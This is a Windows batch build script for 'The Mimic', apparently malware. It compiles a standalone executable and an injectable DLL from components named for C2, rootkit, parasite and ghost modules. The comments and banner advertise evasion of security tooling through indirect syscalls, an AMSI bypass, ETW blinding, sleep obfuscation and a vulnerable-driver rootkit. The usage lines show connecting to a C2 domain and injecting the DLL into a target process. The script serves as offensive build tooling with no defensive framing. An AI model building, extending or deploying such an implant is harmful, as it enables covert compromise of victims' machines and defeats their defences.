@echo off
REM The Mimic — MSVC Build Script (v2 — 2026 evasion)
REM Produces mimic.exe (standalone) and mimic.dll (injectable)
REM
REM Prerequisites: Visual Studio Build Tools (cl.exe in PATH)
REM   Run from "x64 Native Tools Command Prompt"

setlocal

set CFLAGS=/O2 /DNDEBUG /EHsc /std:c++17 /W3 /MT
set LIBS=winhttp.lib bcrypt.lib crypt32.lib advapi32.lib user32.lib gdi32.lib psapi.lib shell32.lib
REM v2 uses mimic_syscalls_v2.h (indirect syscalls) and mimic_rootkit_v2.cpp (wsftprm.sys)
set SRCS=mimic_profiler.cpp mimic_parasite.cpp mimic_c2.cpp mimic_ghost.cpp mimic_brain.cpp mimic_rootkit_v2.cpp mimic_main.cpp

REM Ensure v2 headers are used — rename if needed
if not exist mimic_syscalls.h.bak (
    if exist mimic_syscalls.h (
        copy mimic_syscalls.h mimic_syscalls.h.bak >nul
        copy mimic_syscalls_v2.h mimic_syscalls.h >nul
        echo [*] Activated v2 syscall engine
    )
)

echo.
echo ========================================
echo  The Mimic — Native Build (2026 Edition)
echo ========================================
echo.
echo  Evasion: Indirect syscalls, HW BP AMSI,
echo           ETW blind, sleep obfuscation,
echo           wsftprm.sys BYOVD, callback removal
echo.

REM Build standalone EXE
echo [1/2] Building mimic.exe (standalone)...
cl %CFLAGS% /Fe:mimic.exe %SRCS% /link %LIBS% /SUBSYSTEM:CONSOLE
if %ERRORLEVEL% NEQ 0 (
    echo [!] EXE build failed
    goto :end
)
echo [+] mimic.exe built successfully
echo.

REM Build injectable DLL
echo [2/2] Building mimic.dll (injectable)...
cl %CFLAGS% /LD /Fe:mimic.dll %SRCS% /link %LIBS% /DEF:NUL
if %ERRORLEVEL% NEQ 0 (
    echo [!] DLL build failed
    goto :end
)
echo [+] mimic.dll built successfully
echo.

REM Clean intermediates
del *.obj 2>nul
del *.pdb 2>nul
del *.exp 2>nul
del *.lib 2>nul

REM Show results
echo.
echo ========================================
echo  Build Complete
echo ========================================
for %%f in (mimic.exe mimic.dll) do (
    if exist %%f (
        for %%s in (%%f) do echo  %%f    %%~zs bytes
    )
)
echo.
echo Usage:
echo   Standalone:  mimic.exe --domain your-c2.com
echo   Demo mode:   mimic.exe --demo
echo   Injection:   injector.exe mimic.dll ^<target_pid^>
echo.

:end
endlocal
